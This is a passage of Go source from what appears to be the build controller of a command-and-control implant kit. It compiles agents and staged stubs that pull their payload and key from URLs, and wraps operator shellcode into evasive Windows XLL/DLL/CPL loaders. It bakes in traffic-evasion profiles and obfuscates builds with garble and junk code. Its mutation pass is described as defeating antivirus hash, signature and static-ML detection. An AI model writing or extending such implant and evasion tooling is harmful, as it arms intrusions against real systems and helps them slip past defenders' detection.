	emit(buildEvent{Type: "stage", Stage: stageCoreCfg, State: "done", Detail: "corecfg append"})
	// The key is the operator's, not the artefact's: it is baked in now and the
	// file has no further use. Same for the tokens.
	_ = os.Remove(keyPath)
	if canaryPath != "" {
		_ = os.Remove(canaryPath)
	}

	// AND WHAT IS NOT BAKED IS SAID, as a skipped stage rather than as silence.
	//
	// The engine writes `profile.yaml` into the job directory for every build
	// and the Rust branch passes it to nothing, because the appended blob has no
	// evasion-profile field — there is no route for it, unlike the canary
	// tokens, which had one and were simply not connected. So an operator
	// configures jitter, cadence, keying, `obfs` and an SNI to mimic, picks
	// Rust, and gets an artefact with none of it.
	//
	// The page's own diagram gave a FALSE reason for that — it labelled the
	// profile node "go only — the Rust core reads the appended blob", while the
	// blob's `profile` field is the CAPABILITY profile name, not the evasion
	// one. A reader comparing it with the Go path's label ("identity, keying,
	// timing, disguise — baked by kitgen") concluded those reach the core by
	// another route. They do not. Review 2026-11-30.
	// A SKIPPED STAGE, ON THE STAGE THAT WAS ACTUALLY SKIPPED.
	//
	// This was `kitgen/skipped`, and that attribution was wrong in a way a live
	// run made obvious: it landed after TWO `kitgen/done` events, because the
	// rust path resolves kitgen up front and then runs the stamp through it. An
	// operator watched a finished step be marked skipped. Measured 2026-12-04
	// off the raw SSE stream.
	//
	// I FIRST MOVED IT TO A LOG LINE AND THAT WAS WORSE, which
	// TestTheRustBranchHandsKitgenAnArgvItCanActuallyUse said out loud: "a
	// skipped stage is the honest shape: the operator sees that it was dropped,
	// and why." That is a recorded decision about VISIBILITY and it is right. My
	// finding was about ATTRIBUTION, and it is also right. Both are satisfied by
	// giving the drop its own stage instead of borrowing a step that ran.
	const profileDrop = "the evasion profile is NOT baked into a Rust core: the appended " +
		"blob carries the operator key, caps, the build id, the identify string and the " +
		"canary tokens, and nothing else. Jitter, cadence, keying, obfs and SNI mimicry " +
		"are Go-only"
	emit(buildEvent{Type: "stage", Stage: stageProfile, State: "skipped", Detail: profileDrop})
	// AND ONCE AS A LOG LINE, because on the RUST path the stage list is not on
	// screen: `setPipeKind` hides `#flow-list-wrap` for anything but `rascal`,
	// and `flowRustCore`'s node sub-text is hardcoded — so a stage detail
	// reaches no visible element here. The recorded decision this sentence
	// exists for is "the operator SEES that it was dropped, and why", and a
	// stage event alone does not deliver it on this path.
	//
	// `[!]` is the engine's own convention for an operator warning in this
	// stream (see the network-fetch OPSEC line); without it `hlLogLine` renders
	// it in the log box's dimmest style.
	emit(buildEvent{Type: "log", Line: "[!] " + profileDrop})
	// AND THE TERMINAL EVENT, which this branch did not emit. It returned nil,
	// and it was the only one of the five build paths that did: the raw-host,
	// docker, shellcode and kitgen paths all end in finishArtifact.
	//
	// WHAT THAT COST, measured by review 2026-11-30 with an -overlay probe: a
	// SUCCESSFUL Rust build emitted keypair, two stage pairs, and nothing else.
	// Only `done` sets a job's `terminal` and `artifact`, so
	// `handleBuildArtifact` and `handleBuildScan` answered 409 forever,
	// `handleBuildStream` polled for as long as the tab was open, and
	// evasion.gohtml's `case 'done'` — where the download link, the Detection
	// Challenge and re-enabling Execute all live — never ran. The screen said
	// "building…" permanently. Then `buildRegistry.sweep` removed the whole job
	// directory after thirty minutes, and `outPath` is inside it, so the stamped
	// core was DELETED. No path is printed either: `kitgen corecfg append`
	// deliberately prints none.
	//
	// The FAILURE path reported correctly the whole time, because `error` sets
	// `terminal`. Only success was silent, which is the worst polarity: twenty
	// minutes of cargo and then a screen that never finishes.
	return finishArtifact(req, outPath, emit)
}

// runBuild executes cfg with the selected strategy, emitting events. It returns
// the absolute artifact path on success. The caller (buildapi.go) owns the emit
// sink (SSE fan-out) and the job lifecycle.
func runBuild(ctx context.Context, req *buildRequest, outDir string, emit func(buildEvent)) (string, error) {
	// shellcode mode wraps operator-supplied shellcode into an evasive Windows
	// loader (XLL/DLL/CPL) via the in-tree Nim generator in loader/sc. It needs no
	// rascal, signing key, or evasion profile, so it short-circuits before the
	// key/profile setup below.
	if buildPathFor(req) == "shellcode" {
		return runShellcodeLoader(ctx, req, outDir, emit)
	}

	// Resolve the signing key. Prefer an operator-supplied pubkey; otherwise
	// generate a keypair and hand the operator the private half out-of-band.
	pub := strings.TrimSpace(req.PubKey)
	if pub == "" {
		p, priv, err := ed25519.GenerateKey(rand.Reader)
		if err != nil {
			return "", fmt.Errorf("generate signing key: %w", err)
		}
		pub = base64.StdEncoding.EncodeToString(p)
		emit(buildEvent{
			Type:    "keypair",
			PubKey:  pub,
			PrivKey: base64.StdEncoding.EncodeToString(priv),
			Detail:  "No signing key supplied — a fresh Ed25519 keypair was generated. SAVE the private key (it is shown only here, on your own machine, and never logged); or supply your own pubkey for a stable key across builds.",
		})
	}

	// Write the evasion profile to a temp file so kitgen can bake it via --profile.
	// JSON is valid YAML; we write the canonical YAML the analyze endpoint produced.
	profPath := ""
	if len(req.ProfileYAML) > 0 && req.Mode != modeStagedName {
		profPath = filepath.Join(outDir, "profile.yaml")
		if err := os.WriteFile(profPath, req.ProfileYAML, 0o600); err != nil {
			return "", fmt.Errorf("write profile: %w", err)
		}
	}

	outName := artifactName(req)
	outPath := filepath.Join(outDir, outName)

	switch buildPathFor(req) {
	case "rust":
		// FIRST, and keyed on the language rather than the strategy: a rust
		// request that reached the Go strategies below would come back as a Go
		// binary under a Rust name, which is the downgrade validateLanguage was
		// written to refuse while nothing routed here.
		return outPath, runRustCore(ctx, req, pub, outPath, emit)
	case "raw-host":
		return outPath, runRawHost(ctx, req, pub, profPath, outPath, emit)
	case "docker":
		return outPath, runDocker(ctx, req, pub, profPath, outPath, emit)
	case "release-download":
		bin, err := ensureReleaseKitgen(ctx, emit)
		if err != nil {
			emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "failed", Detail: err.Error()})
			return "", err
		}
		return outPath, runKitgen(ctx, bin, req, pub, profPath, outPath, emit)
	case "host-kitgen", "":
		bin, err := resolveOrBuildKitgen(ctx, emit)
		if err != nil {
			emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "failed", Detail: err.Error()})
			return "", err
		}
		return outPath, runKitgen(ctx, bin, req, pub, profPath, outPath, emit)
	default:
		return "", fmt.Errorf("unknown build strategy %q", req.Strategy)
	}
}

// artifactName mirrors kitgen's default output naming.
func artifactName(req *buildRequest) string {
	// A RUST ARTEFACT IS NAMED FOR ITS TRIPLE, because that is what the bytes
	// are. GOOS/GOARCH describe the Go path: the UI hardcodes `goarch: 'amd64'`
	// and defaults goos to linux, so a default Rust build wrote an aarch64 ELF
	// as `rascal-linux-amd64` and a Windows triple got no `.exe`.
	if req.Language == "rust" {
		if art, err := rustArtefactFor(req); err == nil {
			return art.Name
		}
		// A request this function cannot name is one runRustCore will refuse
		// with the reason; falling back to the Go name would hide which.
		return "core-rs"
	}
	stem := "rascal"
	switch req.Mode {
	case modeStagedName:
		stem = "stub"
	case modeNimLoaderName:
		stem = "rd_loader"
	}
	name := fmt.Sprintf("%s-%s-%s", stem, req.GOOS, req.GOARCH)
	if req.GOOS == "windows" {
		name += ".exe"
	}
	return name
}

// deployment-mode names (kept in sync with kitgen/builder.go; duplicated as
// controller-local consts because kitgen is package main and not importable).
const (
	modeStagelessName = "stageless"
	modeStagedName    = "staged"
	modeShellcodeName = "shellcode"
	modeNimLoaderName = "nim-loader"
)

// meshAltTag is the build tag that compiles the overlay transport into the
// rascal, and relayAltTag the one that compiles the relay transport in. Both
// mirror kitgen/transport.go so the two stay in sync; nothing structural ties
// them, because kitgen is package main and not importable, so
// TestEffectiveBuildTagsAddsRelayAltForRlyTransports pins the string itself.
const (
	meshAltTag  = "meshalt"
	relayAltTag = "relayalt"
)

// buildIsOverlayTransport reports whether the requested transport is an
// overlay (ovl or ovl+tcp) mode, which requires the meshalt build tag.
func buildIsOverlayTransport(t string) bool {
	t = strings.ToLower(strings.TrimSpace(t))
	return t == "ovl" || t == "ovl+tcp"
}

// buildIsRelayTransport reports whether the requested transport is a relay
// (rly or rly+tcp) mode, which requires the relayalt build tag. An untagged
// rascal cannot start either relay mode: it would parse -transport rly, build
// a mesh and find no relay transport registered.
func buildIsRelayTransport(t string) bool {
	t = strings.ToLower(strings.TrimSpace(t))
	return t == "rly" || t == "rly+tcp"
}

// effectiveBuildTags returns req.CapTags plus the build tag the requested
// transport needs — meshAltTag for an overlay mode, relayAltTag for a relay
// one. Returns nil (not []string{}) when there are no tags, so callers can
// test len(tags) > 0 before adding -tags.
//
// It exists because the raw-host and docker strategies hand these tags to
// `go build` themselves and never run kitgen, which makes this a SECOND copy
// of kitgen's meshTags decision. The two are held to the same table by
// kitgen.TestRelayAltTagIsAddedForRlyTransports and
// TestEffectiveBuildTagsAddsRelayAltForRlyTransports.
func effectiveBuildTags(req *buildRequest) []string {
	tags := append([]string(nil), req.CapTags...)
	for _, t := range []struct {
		tag string
		is  func(string) bool
	}{
		{meshAltTag, buildIsOverlayTransport},
		{relayAltTag, buildIsRelayTransport},
	} {
		if !t.is(req.Transport) {
			continue
		}
		if !slices.Contains(tags, t.tag) {
			tags = append(tags, t.tag)
		}
	}
	return tags
}

// kitgenArgs assembles the kitgen generate argument list and child-process
// environment for req. psk is the MESH_PSK value for staged builds (empty for
// all other modes). Extracted from runKitgen for testability: the same reason
// rawHostLdflags and dockerInnerCmd are separate from their callers.
func kitgenArgs(req *buildRequest, pub, profPath, outPath, psk string) (args []string, env []string) {
	args = []string{"generate", "--os", req.GOOS, "--arch", req.GOARCH, "--out", outPath, "--mode", req.Mode}

	if req.Mode == modeStagedName {
		args = append(args, "--payload-url", req.PayloadURL, "--key-url", req.KeyURL)
		if req.Argv0 != "" {
			args = append(args, "--argv0", req.Argv0)
		}
		env = append(os.Environ(), "MESH_PSK="+psk)
	} else {
		args = append(args, "--key", pub)
		if profPath != "" {
			args = append(args, "--profile", profPath)
		} else {
			args = append(args, "--profile", "none")
		}
		if req.Mode == modeNimLoaderName && req.LoaderDisguise != "" {
			args = append(args, "--loader-disguise", req.LoaderDisguise)
		}
	}
	if req.CapSet != "" && req.CapSet != "full" {
		// kitgen owns the tag mapping (pkg/capset); pass the NAME, not the tags, so
		// there is exactly one resolver. --caps for an explicit custom allowlist.
		if req.CapSet == "custom" {
			args = append(args, "--caps", strings.TrimPrefix(req.Caps, "core,"))
		} else {
			args = append(args, "--capset", req.CapSet)
		}
	}
	if req.Garble {
		if req.GarbleLiterals {
			args = append(args, "--garble-literals")
		} else {
			args = append(args, "--garble")
		}
	}
	if req.Mutate {
		// The goal travels with the flag. Bare --mutate is left meaning
		// fingerprint-removal so an existing saved build does not silently
		// change what it produces.
		if req.MutateGoal == "conform" {
			args = append(args, "--mutate=conform")
		} else {
			args = append(args, "--mutate")
		}
	}
	if req.JunkCode {
		args = append(args, "--junk-code")
		if req.IATCamouflage != "" && req.IATCamouflage != "auto" {
			args = append(args, "--iat-camouflage", req.IATCamouflage)
		}
	}
	if req.Transport != "" {
		args = append(args, "--transport", req.Transport)
	}
	if req.OvlPeers != "" {
		for _, p := range strings.Split(req.OvlPeers, ",") {
			p = strings.TrimSpace(p)
			if p != "" {
				args = append(args, "--ovl-peer", p)
			}
		}
	}
	if req.OvlListen != "" {
		args = append(args, "--ovl-listen", req.OvlListen)
	}
	if req.OvlAllow != "" {
		args = append(args, "--ovl-allow", req.OvlAllow)
	}
	// The five relay settings, passed through unvalidated: kitgen owns every
	// rule about them and would refuse a bad one with the flag's own name,
	// which is the message an operator can act on.
	//
	// Not for the staged stub, which carries no rascal flags at all — kitgen
	// would warn and drop the whole bake, so sending them is five argv
	// entries whose only effect is a line of noise. --rly-anytime is a kitgen
	// BOOLEAN and takes no value, so a false one is omitted entirely rather
	// than passed as "false", which kitgen would read as the next flag's
	// value.
	if req.Mode != modeStagedName {
		for _, f := range []struct{ flag, val string }{
			{"--rly-host", req.RlyHost},
			{"--rly-lifetime", req.RlyLifetime},
			{"--rly-idle", req.RlyIdle},
			{"--rly-signal", req.RlySignal},
		} {
			if f.val != "" {
				args = append(args, f.flag, f.val)
			}
		}
		if req.RlyAnytime {
			args = append(args, "--rly-anytime")
		}
	}
	return args, env
}

// runKitgen invokes `kitgen generate` and streams its output, mapping kitgen's
// stage markers to pipeline events. Staged mode passes $MESH_PSK via cmd.Env.
func runKitgen(ctx context.Context, kitgenBin string, req *buildRequest, pub, profPath, outPath string, emit func(buildEvent)) error {
	if req.Mode == modeStagedName {
		psk := os.Getenv("MESH_PSK")
		if psk == "" {
			return fmt.Errorf("staged build needs $MESH_PSK in the controller's environment (never on argv); set it and retry")
		}
		if req.PayloadURL == "" || req.KeyURL == "" {
			return fmt.Errorf("staged build needs a payload URL and a key URL")
		}
	}

	args, env := kitgenArgs(req, pub, profPath, outPath, os.Getenv("MESH_PSK"))

	// THE ARGV IS KNOWN HERE AND THE BINARY IS KNOWN HERE, which is why the
	// compatibility gate sits in this function and not at resolve time: it is
	// the only point that can compare the two. Both kitgen strategies pass
	// through here, so release-download is covered by the same check.
	bin, err := ensureKitgenUnderstands(ctx, kitgenBin, args, emit)
	if err != nil {
		emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "failed", Detail: err.Error()})
		return err
	}

	// Reported AFTER the gate, so the stage names the kitgen that actually runs
	// and a build that is about to fail on an unusable one is never marked done.
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "done", Detail: "kitgen: " + bin})

	cmd := exec.CommandContext(ctx, bin, args...)
	if env != nil {
		cmd.Env = env
	}
	return streamProcess(cmd, req, outPath, emit)
}

// runRawHost does a plain host `go build`/`garble build` of the rascal (or stub),
// baking the key + profile via -ldflags. It skips the kitgen-only stages honestly.
func runRawHost(ctx context.Context, req *buildRequest, pub, profPath, outPath string, emit func(buildEvent)) error {
	if req.Mode == modeNimLoaderName {
		emit(buildEvent{Type: "stage", Stage: stageNimWrap, State: "failed",
			Detail: "raw-host does not implement the nim-loader wrap — use the host-kitgen strategy (it drives the full kitgen nim-loader pipeline)"})
		return fmt.Errorf("raw-host cannot build nim-loader; use host-kitgen")
	}
	root, err := findRepoRoot()
	if err != nil {
		return err
	}
	goBin, err := exec.LookPath("go")
	if err != nil {
		return fmt.Errorf("raw-host needs `go` on the build host: %w", err)
	}
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "skipped", Detail: "raw-host: no kitgen (direct host build)"})
	emit(buildEvent{Type: "stage", Stage: stageToolchain, State: "done", Detail: "raw-host: using the host Go toolchain"})
	emit(buildEvent{Type: "stage", Stage: stageWorkspace, State: "skipped", Detail: "raw-host: builds in-tree"})
	emit(buildEvent{Type: "stage", Stage: stagePermute, State: "skipped", Detail: "raw-host: permutation/junk-code is a kitgen-only stage"})

	// Assemble -ldflags: burn-in the operator pubkey + baked profile (base64 YAML),
	// mirroring kitgen/builder.go buildLdflags for the stageless/staged rascal.
	// rawHostLdflags handles the non-staged path (pubkey, profile, canary,
	// capability and transport stamps). The staged path inlines PSK/URLs here.
	target := "./rascal"
	var env []string
	var ld string
	if req.Mode == modeStagedName {
		psk := os.Getenv("MESH_PSK")
		if psk == "" {
			return fmt.Errorf("staged build needs $MESH_PSK in the controller's environment (never on argv)")
		}
		if req.PayloadURL == "" || req.KeyURL == "" {
			return fmt.Errorf("staged build needs a payload URL and a key URL")
		}
		target = "./cmd/stub"
		ld = "-s -w"
		ld += fmt.Sprintf(" -X 'main.payloadURL=%s' -X 'main.keyURL=%s' -X 'main.psk=%s'", req.PayloadURL, req.KeyURL, psk)
		if req.Argv0 != "" {
			ld += fmt.Sprintf(" -X 'main.argv0=%s'", req.Argv0)
		}
		env = append(hostBuildEnv(req), "MESH_PSK="+psk)
	} else {
		ld = rawHostLdflags(req, pub, profPath)
		env = hostBuildEnv(req)
	}
	allTags := effectiveBuildTags(req)
	buildArgs := []string{"build", "-ldflags", ld, "-trimpath", "-o", outPath, target}
	if len(allTags) > 0 {
		buildArgs = []string{"build", "-tags", strings.Join(allTags, ","),
			"-ldflags", ld, "-trimpath", "-o", outPath, target}
	}
	var cmd *exec.Cmd
	if req.Garble {
		garble, gerr := exec.LookPath("garble")
		if gerr != nil {
			return fmt.Errorf("--garble needs the garble obfuscator on the build host (go install mvdan.cc/garble@latest) — no silent plain build: %w", gerr)
		}
		// -tiny only by default; -literals is opt-in because it measured 31.8 -> 87.5 MB
		// on this codebase (see Makefile). The Evasion Builder posts garbleLiterals.
		gflags := []string{"-tiny", "-seed=random"}
		if req.GarbleLiterals {
			gflags = append([]string{"-literals"}, gflags...)
		}
		cmd = exec.CommandContext(ctx, garble, append(gflags, buildArgs...)...)
	} else {
		cmd = exec.CommandContext(ctx, goBin, buildArgs...)
	}
	cmd.Dir = root
	cmd.Env = env
	emit(buildEvent{Type: "stage", Stage: stageCompile, State: "running", Detail: "raw-host: " + filepath.Base(cmd.Path) + " build " + target})
	if err := streamOnly(cmd, req, emit, stageCompile); err != nil {
		return err
	}
	emit(buildEvent{Type: "stage", Stage: stagePermute, State: "skipped"})
	if req.Mutate {
		// The artifact pkg/mutate is about to rewrite in place is the only
		// chance to measure "before" — there is no artifact left to scan
		// afterward. See scanPipelineStage's own doc comment.
		scanPipelineStage(outPath, stageCompile, emit)
		if err := rawHostMutate(req, outPath, emit); err != nil {
			return err
		}
	}
	return finishArtifact(req, outPath, emit)
}

// scanPipelineStage scores an artifact at ONE point in the build pipeline with
// the built-in scanner (never the vendor *Engine — a DLL path is an operator
// choice this background goroutine has no business making) and emits it as a
// "scan" event tagged with the stage it belongs to. A scan failure is logged
// as a detail line on the SAME stage rather than failing the build: a build
// that succeeded must not be reported as failed because its OWN measurement
// tool stumbled (e.g. the artifact briefly locked by an AV real-time scanner on
// Windows). IncludeGoFingerprint is always on here: a pipeline checkpoint is
// exactly the place that question belongs, and it costs nothing extra (see
// Options.IncludeGoFingerprint's own doc comment for why it never scores).
func scanPipelineStage(path, stage string, emit func(buildEvent)) {
	fi, err := os.Stat(path)
	if err != nil || fi.Size() > maxChallengeArtifact {
		return // same bound as the Detection Challenge endpoint; silently skip rather than block the build
	}
	data, err := os.ReadFile(path)
	if err != nil {
		emit(buildEvent{Type: "log", Stage: stage, Line: "pipeline scan skipped: " + err.Error()})
		return
	}
	sc := scanengine.NewBuiltin()
	res, err := sc.Scan(data, scanengine.Options{IncludeGoFingerprint: true})
	if err != nil {
		emit(buildEvent{Type: "log", Stage: stage, Line: "pipeline scan skipped: " + err.Error()})
		return
	}
	res.File = filepath.Base(path)
	// Same bytes, so the conform axis and the scanengine axis are the SAME
	// checkpoint, not two reads that could race a concurrent mutate pass.
	axis := computeConformAxis(data)
	emit(buildEvent{Type: "scan", Stage: stage, Scan: &res, Conform: &axis})
}

// rawHostMutate runs the same pkg/mutate post-build pass kitgen runs, in-process
// (raw-host imports the package directly instead of driving a kitgen binary, and
// the pass is a pure Go byte-edit, so it is not actually a kitgen-only
// capability). The goal selection mirrors kitgen/builder.go exactly so the two
// strategies agree on what "conform" means: the goals disagree per field, and
// whichever runs here is the byte image the Detection Challenge panel then scores.
func rawHostMutate(req *buildRequest, outPath string, emit func(buildEvent)) error {
	format := mutate.FormatForOS(req.GOOS)
	if format == mutate.FormatUnsupported {
		emit(buildEvent{Type: "stage", Stage: stageMutate, State: "skipped",
			Detail: fmt.Sprintf("raw-host: %s produces no PE/ELF/Mach-O to mutate", req.GOOS)})
		return nil
	}
	var opts mutate.Options
	var goal string
	switch req.MutateGoal {
	case "", "fingerprint":
		opts = mutate.Options{}
		goal = "fingerprint-removal — defeats hash/signature matching"
	case "conform":
		opts = mutate.Conformity()
		goal = "conformity — aims at header-anomaly hunting and static ML"
	default:
		emit(buildEvent{Type: "stage", Stage: stageMutate, State: "failed",
			Detail: "raw-host: unknown --mutate goal " + req.MutateGoal})
		return fmt.Errorf("raw-host: unknown --mutate goal %q (fingerprint | conform)", req.MutateGoal)
	}
	// The fingerprint goal leaves AdHocResign false, which is right for PE/ELF but
	// yields a Mach-O the darwin kernel kills on first run: the pass invalidates
	// the code signature and nothing re-signs it (pkg/mutate/macho.go measured exit
	// 137). The platform enforces the signature, so for a Mach-O the re-sign is not
	// optional — make it explicit rather than ship a binary that cannot start.
	// (Conformity() already sets it; this only affects fingerprint-on-darwin.)
	if format == mutate.FormatMachO {
		opts.AdHocResign = true
	}
	emit(buildEvent{Type: "stage", Stage: stageMutate, State: "running", Detail: "raw-host: goal " + goal})
	rep, err := mutate.FileWith(outPath, opts)
	if err != nil {
		emit(buildEvent{Type: "stage", Stage: stageMutate, State: "failed", Detail: err.Error()})
		return fmt.Errorf("raw-host mutate: %w", err)
	}
	detail := strings.Join(append(append([]string(nil), rep.Applied...), rep.Skipped...), "; ")
	if detail == "" {
		detail = "no metadata field needed changing"
	}
	emit(buildEvent{Type: "stage", Stage: stageMutate, State: "done", Detail: detail})
	return nil
}

// rawHostLdflags assembles the -ldflags value for a raw-host or docker go
// build from the non-staged path. Extracted for testability.
func rawHostLdflags(req *buildRequest, pub, profPath string) string {
	ld := "-s -w"
	ld += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/signing.publicKeyB64=%s'", pub)
	if profPath != "" {
		raw, rerr := os.ReadFile(profPath)
		if rerr == nil && len(raw) > 0 {
			ld += fmt.Sprintf(" -X 'main.profileDefaultB64=%s'", base64.StdEncoding.EncodeToString(raw))
		}
	}
	if req.CanaryB64 != "" {
		ld += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.CanaryTokensB64=%s'", req.CanaryB64)
	}
	if req.CapSet != "" && req.CapSet != "full" {
		ld += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.Profile=%s'", req.CapSet)
	}
	if req.Caps != "" {
		ld += fmt.Sprintf(" -X 'internal/sync-mesh/pkg/buildtag.Caps=%s'", req.Caps)
	}
	if req.Transport != "" {
		ld += fmt.Sprintf(" -X 'main.transportDefault=%s'", req.Transport)
	}
	// THE SYMBOL NAMES ARE NOT A CHOICE HERE: yggPeersDefault /
	// yggListenDefault / yggAllowDefault are fixed by the rascal's own var
	// declarations (rascal/transport_flags.go) and cannot be chosen here. The
	// naming rule's scope is the agent binary; this file is operator-side
	// (never reaches a target). Do not "fix" these literals — changing them
	// breaks the stamp.
	//
	// This paragraph used to open "Ruling AF:", a bare planning-ledger token
	// that resolves nowhere in this tree: it is not a persistence ruling, so
	// docs/superpowers/rulings-persistence.md is deliberately not where it
	// belongs, and no other register carries it. The rule itself was already
	// stated in full right here, so the token was the only part a reader could
	// not follow — dropped rather than registered. That is the opposite of the
	// R77 case, where the contract was NOT written in place and a
	// reconstructed register row is what made three citations resolvable.
	if req.OvlPeers != "" {
		ld += fmt.Sprintf(" -X 'main.yggPeersDefault=%s'", req.OvlPeers)
	}
	if req.OvlListen != "" {
		ld += fmt.Sprintf(" -X 'main.yggListenDefault=%s'", req.OvlListen)
	}
	if req.OvlAllow != "" {
		ld += fmt.Sprintf(" -X 'main.yggAllowDefault=%s'", req.OvlAllow)
	}
	// The five relay stamps. THIS IS NOT IN THE PLAN'S LINE LIST and is here
	// anyway, because the alternative is worse than the extra lines: this
	// strategy and the docker one never run kitgen, so without these a
	// raw-host build of a relay request compiles WITH -tags relayalt
	// (effectiveBuildTags adds it) and bakes none of the posture — a kit that
	// is relay-capable and runs on whatever the rascal's own flag defaults
	// are, which for a requested `persistent` hub is the burst posture. The
	// overlay half has a test that holds all four emitters to one answer
	// precisely so that cannot happen; adding fields that only one of them
	// honours would break that invariant quietly.
	//
	// Same naming ruling as the ygg* literals above: rlyHostDefault and its
	// four siblings are fixed by the rascal's own var declarations
	// (rascal/main.go) and cannot be chosen here. A false RlyAnytime is not
	// stamped (relayBoolStamp says why).
	for _, s := range []struct{ name, val string }{
		{"rlyHostDefault", req.RlyHost},
		{"rlyLifetimeDefault", req.RlyLifetime},
		{"rlyIdleDefault", req.RlyIdle},
		{"rlySignalDefault", req.RlySignal},
		{"rlyAnytimeDefault", relayBoolStamp(req.RlyAnytime)},
	} {
		if s.val != "" {
			ld += fmt.Sprintf(" -X 'main.%s=%s'", s.name, s.val)
		}
	}
	return ld
}

// relayBoolStamp renders a baked boolean for a linker -X, whose value can only
// be a string. False becomes the EMPTY string and not "false", so the stamp is
// skipped: to the rascal an absent stamp means "the flag's own default", where
// a literal "false" means the operator asked for no bypass — and the rascal
// refuses an asked-for relay setting under a non-relay transport, so a "false"
// stamp would turn a question nobody raised into a kit that will not start.
// Mirrors kitgen/builder.go's boolStamp.
func relayBoolStamp(b bool) string {
	if b {
		return "true"
	}
	return ""
}

// dockerInnerCmd assembles the shell command string run inside the container,
// for inspection without launching Docker.
func dockerInnerCmd(req *buildRequest, ld, inName, target string) string {
	allTags := effectiveBuildTags(req)
	tagArg := ""
	if len(allTags) > 0 {
		tagArg = fmt.Sprintf("-tags %s ", strings.Join(allTags, ","))
	}
	inner := fmt.Sprintf("cd /src && GOOS=%s GOARCH=%s CGO_ENABLED=0 ", req.GOOS, req.GOARCH)
	if req.Garble {
		glit := ""
		if req.GarbleLiterals {
			glit = "-literals "
		}
		inner += fmt.Sprintf("garble %s-tiny -seed=random build %s-ldflags %q -trimpath -o /out/%s %s", glit, tagArg, ld, inName, target)
	} else {
		inner += fmt.Sprintf("go build %s-ldflags %q -trimpath -o /out/%s %s", tagArg, ld, inName, target)
	}
	return inner
}

// hostBuildEnv builds the cross-compile env for a raw host go build.
func hostBuildEnv(req *buildRequest) []string {
	env := os.Environ()
	out := make([]string, 0, len(env)+3)
	skip := map[string]bool{"GOOS": true, "GOARCH": true, "CGO_ENABLED": true}
	for _, e := range env {
		k := e
		if i := strings.IndexByte(e, '='); i >= 0 {
			k = e[:i]
		}
		if !skip[k] {
			out = append(out, e)
		}
	}
	return append(out, "GOOS="+req.GOOS, "GOARCH="+req.GOARCH, "CGO_ENABLED=0")
}

// runDocker runs a containerized raw-host build: build (once) the pinned builder
// image, then `docker run` a go build with the repo mounted and the artifact
// written to a mounted out dir. Fails honestly if the daemon/image is unavailable.
func runDocker(ctx context.Context, req *buildRequest, pub, profPath, outPath string, emit func(buildEvent)) error {
	if req.Mode == modeNimLoaderName {
		emit(buildEvent{Type: "stage", Stage: stageNimWrap, State: "failed", Detail: "docker builder image carries go+garble+zig but not nim — use host-kitgen for nim-loader"})
		return fmt.Errorf("docker strategy cannot build nim-loader; use host-kitgen")
	}
	dockerBin := os.Getenv("DOCKER")
	if dockerBin == "" {
		dockerBin = "docker"
	}
	if _, err := exec.LookPath(dockerBin); err != nil {
		return fmt.Errorf("docker strategy needs the docker CLI (set $DOCKER or install docker): %w", err)
	}
	root, err := findRepoRoot()
	if err != nil {
		return err
	}
	dockerfile := filepath.Join(root, "build", "Dockerfile.kitgen")
	if _, err := os.Stat(dockerfile); err != nil {
		return fmt.Errorf("docker builder Dockerfile missing at %s", dockerfile)
	}

	// Build the image (idempotent; docker layer-caches). Never uses the raccoon-mesh
	// network (that belongs to the off-limits mesh-bridge container).
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "running", Detail: "docker: building the builder image (" + dockerImageTag + ")"})
	bcmd := exec.CommandContext(ctx, dockerBin, "build", "-f", dockerfile, "-t", dockerImageTag, root)
	if err := streamOnly(bcmd, req, emit, stageKitgen); err != nil {
		return fmt.Errorf("docker image build failed (is the daemon running?): %w", err)
	}
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "done"})
	emit(buildEvent{Type: "stage", Stage: stageToolchain, State: "done", Detail: "docker: image go toolchain"})
	emit(buildEvent{Type: "stage", Stage: stageWorkspace, State: "skipped", Detail: "docker: repo mounted read-only"})
	emit(buildEvent{Type: "stage", Stage: stagePermute, State: "skipped", Detail: "docker: kitgen-only stage"})

	// The output dir MUST live under a path the Docker daemon shares with the host.
	// The caller's outPath is typically a per-job temp dir (os.MkdirTemp → /tmp,
	// which on macOS resolves under /var/folders); Docker Desktop shares neither
	// /var/folders nor /private/tmp by default, so a bind mount there silently
	// writes into the VM and the host sees no artifact. The repo root IS shared
	// (we already mount it at /src), so stage the build output in a temp dir under
	// root and move the artifact to outPath afterwards.
	hostOut, err := os.MkdirTemp(root, ".rd-build-out-")
	if err != nil {
		return fmt.Errorf("create shared build-output dir: %w", err)
	}
	defer os.RemoveAll(hostOut)

	// -ldflags baked in-container. Staged PSK flows via the container env, not argv.
	// rawHostLdflags handles the non-staged path (same stamps as runRawHost).
	target := "./rascal"
	var ld string
	dargs := []string{"run", "--rm", "--network", "none",
		"-v", root + ":/src:ro", "-v", hostOut + ":/out"}
	inName := filepath.Base(outPath)
	if req.Mode == modeStagedName {
		psk := os.Getenv("MESH_PSK")
		if psk == "" {
			return fmt.Errorf("staged build needs $MESH_PSK in the controller's environment")
		}
		if req.PayloadURL == "" || req.KeyURL == "" {
			return fmt.Errorf("staged build needs a payload URL and a key URL")
		}
		target = "./cmd/stub"
		ld = "-s -w"
		ld += fmt.Sprintf(" -X 'main.payloadURL=%s' -X 'main.keyURL=%s' -X 'main.psk=%s'", req.PayloadURL, req.KeyURL, psk)
		if req.Argv0 != "" {
			ld += fmt.Sprintf(" -X 'main.argv0=%s'", req.Argv0)
		}
		dargs = append(dargs, "-e", "MESH_PSK") // value passed via the host env below
	} else {
		ld = rawHostLdflags(req, pub, profPath)
	}
	inner := dockerInnerCmd(req, ld, inName, target)
	dargs = append(dargs, dockerImageTag, "sh", "-c", inner)

	rcmd := exec.CommandContext(ctx, dockerBin, dargs...)
	rcmd.Env = os.Environ() // carries MESH_PSK for staged (docker -e MESH_PSK reads it)
	emit(buildEvent{Type: "stage", Stage: stageCompile, State: "running", Detail: "docker: containerized go build"})
	if err := streamOnly(rcmd, req, emit, stageCompile); err != nil {
		return err
	}
	// Move the artifact out of the shared staging dir to the caller's outPath.
	// (Rename across dirs; fall back to copy if they straddle a filesystem.)
